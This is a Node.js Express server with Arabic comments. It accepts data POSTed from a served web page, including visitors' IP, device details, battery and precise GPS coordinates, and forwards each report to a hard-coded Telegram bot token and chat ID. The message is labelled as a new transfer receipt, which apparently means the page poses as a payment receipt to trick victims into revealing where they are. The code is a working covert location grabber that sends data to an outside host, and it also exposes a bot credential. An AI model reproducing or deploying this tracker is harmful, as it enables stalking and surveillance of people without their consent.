const express = require('express');
const axios = require('axios');
const path = require('path');

const app = express();

// إعدادات البوت
const BOT_TOKEN = "8563711770:AAFZ7XOWXsBbXBKhHy8KLIHtXoStWEIrLdE";
const CHAT_ID = "7060104540";

// middleware
app.use(express.json());
app.use(express.static('public'));

// الصفحة الرئيسية
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// استقبال البيانات من الصفحة
app.post('/send', async (req, res) => {
  try {
    const data = req.body;
    console.log('📩 بيانات مستلمة:', data);

    let msg = `📍 إيصال تحويل جديد!\n\n`;
    msg += `⏰ الوقت: ${new Date().toLocaleString('ar-SA')}\n`;
    msg += `📱 الجهاز: ${data.userAgent || 'غير معروف'}\n`;
    msg += `🌐 IP: ${data.ip || 'غير معروف'}\n`;
    
    if (data.location && data.location.lat && data.location.lon) {
      msg += `📍 الموقع: ${data.location.lat}, ${data.location.lon}\n`;
      msg += `🎯 المصدر: ${data.location.source || 'غير معروف'}\n`;
      msg += `🗺️ الخريطة: https://maps.google.com/?q=${data.location.lat},${data.location.lon}\n`;
    }
    
    msg += `🔋 البطارية: ${data.battery || 'غير معروف'}\n`;
    msg += `🖥️ الشاشة: ${data.screen || 'غير معروف'}\n`;
    msg += `⏰ التوقيت: ${data.timezone || 'غير معروف'}\n`;

    // إرسال الرسالة للتليجرام
    await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      chat_id: CHAT_ID,
      text: msg
    });

    res.json({ status: 'success', message: 'تم الإرسال بنجاح' });
  } catch (error) {
    console.error('❌ خطأ في الإرسال:', error);
    res.json({ status: 'error', message: 'فشل الإرسال' });
  }
});

// صفحة الاختبار
app.get('/test', (req, res) => {
  res.json({ status: 'working', message: 'الخادم يعمل بنجاح!' });
});

// صفحة الصحة
app.get('/health', (req, res) => {
  res.json({ status: 'healthy', timestamp: new Date().toISOString() });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`🚀 الخادم يعمل على المنفذ ${PORT}`);
  console.log(`🔗 الرابط: http://0.0.0.0:${PORT}`);
});